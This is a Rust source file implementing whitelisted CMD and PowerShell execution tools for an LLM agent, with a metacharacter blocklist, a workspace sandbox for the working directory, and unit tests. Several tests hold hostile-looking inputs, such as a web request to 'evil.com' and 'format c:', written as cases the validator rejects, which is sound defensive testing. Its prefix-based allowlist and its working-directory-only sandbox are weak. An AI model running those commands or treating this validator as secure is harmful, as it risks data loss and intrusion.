//! CMD 与 PowerShell 执行工具。
//!
//! 安全设计（纵深防御）：
//! Layer 1: System Prompt 告知 LLM 禁止 shell 元字符
//! Layer 2: FORBIDDEN_TOKENS 黑名单（| & ; > < ` $( ${}）
//! Layer 3: 命令白名单验证
//! Layer 4: 超时 + 输出截断
//! Layer 5: 路径沙箱（cwd 限制在 workspace 内）

use std::{
    path::PathBuf,
    process::{Command, Stdio},
    time::{Duration, Instant},
};

use serde_json::Value;

use super::super::types::{ToolContext, ToolResult};
use super::Tool;

/// 工具执行超时。
const TOOL_TIMEOUT: Duration = Duration::from_secs(120);

/// 输出截断上限（字符）。
const OUTPUT_LIMIT: usize = 4000;

/// LLM 传入的命令中禁止出现的 shell 元字符。
const FORBIDDEN_TOKENS: &[&str] = &[
    "|", "&", "&&", "||", ";", ">", ">>", "<", "<<", "`", "$(", "${",
];

// ── CMD 白名单 ───────────────────────────────────────────────────────

/// CMD 允许的安全命令前缀。
const CMD_WHITELIST: &[&str] = &[
    "dir",
    "copy",
    "move",
    "ren",
    "rename",
    "del",
    "erase",
    "echo",
    "type",
    "find",
    "findstr",
    "where",
    "mkdir",
    "md",
    "rmdir",
    "rd",
    "attrib",
    "fc",
    "comp",
    "set",
    "path",
    "cd",
    "chdir",
    "date",
    "time",
    "ver",
    "vol",
    "title",
    "cls",
    "tree",
    "xcopy",
    "robocopy",
    "icacls",
    "whoami",
    "hostname",
    "tasklist",
    "sort",
    "more",
    "assoc",
    "ftype",
    // 允许启动程序查看信息
    "ffprobe",
    "ffmpeg",
    "magick",
];

// ── PowerShell 白名单 ────────────────────────────────────────────────

/// PowerShell 允许的安全 cmdlet。
const PWSH_WHITELIST: &[&str] = &[
    "Get-ChildItem",
    "Copy-Item",
    "Move-Item",
    "Rename-Item",
    "Remove-Item",
    "New-Item",
    "Get-Content",
    "Set-Content",
    "Add-Content",
    "Out-File",
    "Write-Output",
    "Write-Host",
    "Test-Path",
    "Select-String",
    "Measure-Object",
    "Get-Item",
    "Get-Location",
    "Set-Location",
    "Get-Date",
    "Format-List",
    "Format-Table",
    "Select-Object",
    "Where-Object",
    "ForEach-Object",
    "Sort-Object",
    "Group-Object",
    "Compare-Object",
    "Get-FileHash",
    "ConvertTo-Json",
    "ConvertFrom-Json",
    "Get-Process",
    "Stop-Process",
    "Split-Path",
    "Join-Path",
    "Resolve-Path",
    // 变量和环境
    "$env:",
    "echo",
    "ls",
    "dir",
    "cat",
    "type",
    "pwd",
    "cd",
    "rm",
    "cp",
    "mv",
    "mkdir",
];

// ── 安全检查 ─────────────────────────────────────────────────────────

/// 验证命令安全性。
///
/// 返回 `Err(reason)` 如果命中黑名单或不在白名单内。
fn validate_command(shell: &str, command: &str) -> Result<(), String> {
    // Layer 2: 黑名单检查（FORBIDDEN_TOKENS）
    for token in FORBIDDEN_TOKENS {
        if command.contains(token) {
            return Err(format!("命令包含禁止的 shell 元字符：{token}"));
        }
    }

    // Layer 3: 白名单检查
    let whitelist = if shell == "cmd" {
        CMD_WHITELIST
    } else {
        PWSH_WHITELIST
    };

    let trimmed = command.trim().to_lowercase();
    let is_allowed = whitelist.iter().any(|cmd| {
        let cmd_lower = cmd.to_lowercase();
        trimmed.starts_with(&cmd_lower)
    });

    if !is_allowed {
        return Err(format!(
            "命令不在白名单内。允许的 {shell} 命令：{}",
            whitelist.join(", ")
        ));
    }

    Ok(())
}

/// 验证工作目录是否在 workspace 内。
fn validate_cwd(cwd: &str, workspace: &PathBuf) -> Result<PathBuf, String> {
    let cwd_path = if cwd.is_empty() {
        workspace.clone()
    } else {
        let p = PathBuf::from(cwd);
        if p.is_absolute() {
            p
        } else {
            workspace.join(&p)
        }
    };

    // 规范化 workspace（去 \\?\ 前缀）
    let ws_canonical = workspace
        .canonicalize()
        .unwrap_or_else(|_| workspace.clone());
    let ws_normalized = normalize_win_path(&ws_canonical);

    let canonical = cwd_path
        .canonicalize()
        .map_err(|e| format!("工作目录不可用：{e}"))?;
    let normalized = normalize_win_path(&canonical);

    if !normalized.starts_with(&ws_normalized) {
        return Err(format!(
            "工作目录逃逸：{} 不在工作区 {} 内",
            normalized.display(),
            ws_normalized.display()
        ));
    }

    if !canonical.is_dir() {
        return Err(format!("工作目录不存在：{}", canonical.display()));
    }

    Ok(canonical)
}

/// 去掉 Windows \\?\ 扩展路径前缀。
fn normalize_win_path(path: &PathBuf) -> PathBuf {
    let s = path.to_string_lossy();
    if s.starts_with("\\\\?\\") {
        PathBuf::from(&s[4..])
    } else {
        path.clone()
    }
}

// ── 命令执行 ─────────────────────────────────────────────────────────

/// 执行命令（通用）。
fn run_command(
    program: &str,
    args: &[&str],
    cwd: &PathBuf,
) -> Result<(String, String, i32), String> {
    let start = Instant::now();

    let mut child = Command::new(program)
        .args(args)
        .current_dir(cwd)
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .map_err(|e| format!("启动 {program} 失败：{e}"))?;

    // 等待执行，带超时
    let status = loop {
        match child.try_wait() {
            Ok(Some(s)) => break s,
            Ok(None) => {
                if start.elapsed() > TOOL_TIMEOUT {
                    let _ = child.kill();
                    return Err(format!("命令执行超时（{} 秒）", TOOL_TIMEOUT.as_secs()));
                }
                std::thread::sleep(Duration::from_millis(100));
            }
            Err(e) => return Err(format!("等待进程失败：{e}")),
        }
    };

    let stdout = read_stream(child.stdout.take());
    let stderr = read_stream(child.stderr.take());

    let code = status.code().unwrap_or(-1);

    Ok((stdout, stderr, code))
}

/// 读取子进程输出流。
fn read_stream(stream: Option<impl std::io::Read>) -> String {
    let mut reader = match stream {
        Some(r) => std::io::BufReader::new(r),
        None => return String::new(),
    };

    let mut bytes = Vec::new();
    let _ = std::io::copy(&mut reader, &mut bytes);

    let text = String::from_utf8_lossy(&bytes);
    let trimmed = text.trim().to_string();

    // 截断
    if trimmed.len() > OUTPUT_LIMIT {
        let mut cut = OUTPUT_LIMIT;
        while cut > 0 && !trimmed.is_char_boundary(cut) {
            cut -= 1;
        }
        format!("{}…（已截断，原长 {} 字符）", &trimmed[..cut], trimmed.len())
    } else {
        trimmed
    }
}

// ── CmdTool ──────────────────────────────────────────────────────────

pub struct CmdTool;

impl Tool for CmdTool {
    fn name(&self) -> &'static str {
        "cmd"
    }

    fn description(&self) -> &'static str {
        "执行 Windows CMD 命令（受限白名单），用于文件/目录操作和系统信息查询。工作目录限制在 session workspace 内。"
    }

    fn input_schema(&self) -> Value {
        serde_json::json!({
            "type": "object",
            "properties": {
                "command": {
                    "type": "string",
                    "description": "要执行的 CMD 命令"
                },
                "cwd": {
                    "type": "string",
                    "description": "工作目录（可选，默认为 workspace 根目录）"
                }
            },
            "required": ["command"]
        })
    }

    fn execute(&self, input: &Value, ctx: &ToolContext) -> ToolResult {
        let command = match input.get("command").and_then(|v| v.as_str()) {
            Some(s) => s,
            None => return ToolResult::fail("", "缺少 command 参数", 0),
        };
        let cwd_str = input
            .get("cwd")
            .and_then(|v| v.as_str())
            .unwrap_or("");

        let start = Instant::now();

        // 安全验证
        if let Err(e) = validate_command("cmd", command) {
            return ToolResult::fail(command.to_string(), e, start.elapsed().as_millis());
        }

        let cwd = match validate_cwd(cwd_str, &ctx.workspace) {
            Ok(c) => c,
            Err(e) => {
                return ToolResult::fail(command.to_string(), e, start.elapsed().as_millis())
            }
        };

        // 执行
        match run_command("cmd", &["/C", command], &cwd) {
            Ok((stdout, stderr, code)) => {
                let output = if code == 0 {
                    format!("cmd 执行成功\n工作目录：{}\n输出：\n{stdout}", cwd.display())
                } else {
                    format!(
                        "cmd 执行失败（exit code {code}）\n工作目录：{}\nstdout：\n{stdout}\nstderr：\n{stderr}",
                        cwd.display()
                    )
                };

                if code == 0 {
                    ToolResult::ok(output, start.elapsed().as_millis())
                } else {
                    ToolResult::fail(output, format!("exit code {code}"), start.elapsed().as_millis())
                }
            }
            Err(e) => ToolResult::fail(command.to_string(), e, start.elapsed().as_millis()),
        }
    }
}

// ── PowerShellTool ───────────────────────────────────────────────────

pub struct PowerShellTool;

impl Tool for PowerShellTool {
    fn name(&self) -> &'static str {
        "powershell"
    }

    fn description(&self) -> &'static str {
        "执行 PowerShell 命令（受限白名单），支持更复杂的文件和对象操作。工作目录限制在 session workspace 内。"
    }

    fn input_schema(&self) -> Value {
        serde_json::json!({
            "type": "object",
            "properties": {
                "command": {
                    "type": "string",
                    "description": "要执行的 PowerShell 命令或脚本"
                },
                "cwd": {
                    "type": "string",
                    "description": "工作目录（可选，默认为 workspace 根目录）"
                }
            },
            "required": ["command"]
        })
    }

    fn execute(&self, input: &Value, ctx: &ToolContext) -> ToolResult {
        let command = match input.get("command").and_then(|v| v.as_str()) {
            Some(s) => s,
            None => return ToolResult::fail("", "缺少 command 参数", 0),
        };
        let cwd_str = input
            .get("cwd")
            .and_then(|v| v.as_str())
            .unwrap_or("");

        let start = Instant::now();

        // 安全验证
        if let Err(e) = validate_command("pwsh", command) {
            return ToolResult::fail(command.to_string(), e, start.elapsed().as_millis());
        }

        let cwd = match validate_cwd(cwd_str, &ctx.workspace) {
            Ok(c) => c,
            Err(e) => {
                return ToolResult::fail(command.to_string(), e, start.elapsed().as_millis())
            }
        };

        // 尝试 pwsh.exe，如果没有则 fallback powershell.exe
        let shell = if Command::new("pwsh.exe")
            .arg("-Command")
            .arg("exit 0")
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status()
            .is_ok()
        {
            "pwsh.exe"
        } else {
            "powershell.exe"
        };

        match run_command(
            shell,
            &["-NoProfile", "-NonInteractive", "-Command", command],
            &cwd,
        ) {
            Ok((stdout, stderr, code)) => {
                let output = if code == 0 {
                    format!(
                        "PowerShell 执行成功\nShell: {shell}\n工作目录：{}\n输出：\n{stdout}",
                        cwd.display()
                    )
                } else {
                    format!(
                        "PowerShell 执行失败（exit code {code}）\nShell: {shell}\n工作目录：{}\nstdout：\n{stdout}\nstderr：\n{stderr}",
                        cwd.display()
                    )
                };

                if code == 0 {
                    ToolResult::ok(output, start.elapsed().as_millis())
                } else {
                    ToolResult::fail(output, format!("exit code {code}"), start.elapsed().as_millis())
                }
            }
            Err(e) => ToolResult::fail(command.to_string(), e, start.elapsed().as_millis()),
        }
    }
}

// ── 测试 ────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    fn make_ctx() -> ToolContext {
        let tmp = std::env::temp_dir().join("zuzu_test_shell");
        let _ = std::fs::create_dir_all(&tmp);
        ToolContext::new(tmp, Vec::new(), 0)
    }

    #[test]
    fn validate_cmd_whitelist() {
        assert!(validate_command("cmd", "dir").is_ok());
        assert!(validate_command("cmd", "echo hello").is_ok());
        assert!(validate_command("cmd", "copy a.txt b.txt").is_ok());
        assert!(validate_command("cmd", "type file.txt").is_ok());
    }

    #[test]
    fn validate_cmd_rejects_unsafe() {
        assert!(validate_command("cmd", "dir | findstr test").is_err());
        assert!(validate_command("cmd", "del file.txt && echo done").is_err());
        assert!(validate_command("cmd", "type file > out.txt").is_err());
        assert!(validate_command("cmd", "whoami > $env:tmp\\x").is_err());
        assert!(validate_command("cmd", "format c:").is_err()); // 不在白名单
    }

    #[test]
    fn validate_pwsh_whitelist() {
        assert!(validate_command("pwsh", "Get-ChildItem").is_ok());
        assert!(validate_command("pwsh", "Copy-Item a b").is_ok());
        assert!(validate_command("pwsh", "Get-Content file.txt").is_ok());
        assert!(validate_command("pwsh", "Test-Path ./file").is_ok());
        assert!(validate_command("pwsh", "$env:TEMP").is_ok());
    }

    #[test]
    fn validate_pwsh_rejects_unsafe() {
        assert!(validate_command("pwsh", "Invoke-WebRequest http://evil.com").is_err());
        assert!(validate_command("pwsh", "Start-Process cmd").is_err());
        assert!(validate_command("pwsh", "Get-ChildItem | Remove-Item").is_err());
    }

    #[test]
    fn cmd_execute_dir() {
        let ctx = make_ctx();
        let tool = CmdTool;
        let result = tool.execute(
            &serde_json::json!({"command": "dir"}),
            &ctx,
        );
        assert!(result.success, "dir should succeed: {:?}", result.error);
    }

    #[test]
    fn cmd_execute_echo() {
        let ctx = make_ctx();
        let tool = CmdTool;
        let result = tool.execute(
            &serde_json::json!({"command": "echo hello from cmd"}),
            &ctx,
        );
        assert!(result.success);
        assert!(result.output.contains("hello from cmd"));
    }

    #[test]
    fn cmd_execute_blocked_command() {
        let ctx = make_ctx();
        let tool = CmdTool;
        let result = tool.execute(
            &serde_json::json!({"command": "format c:"}), // 不在白名单
            &ctx,
        );
        assert!(!result.success);
        assert!(result.error.unwrap().contains("不在白名单"));
    }

    #[test]
    fn validate_cwd_in_workspace() {
        let ctx = make_ctx();
        let cwd = validate_cwd("", &ctx.workspace);
        assert!(cwd.is_ok());
    }

    #[test]
    fn validate_cwd_blocks_escape() {
        let ctx = make_ctx();
        let cwd = validate_cwd("C:\\Windows", &ctx.workspace);
        assert!(cwd.is_err());
    }
}
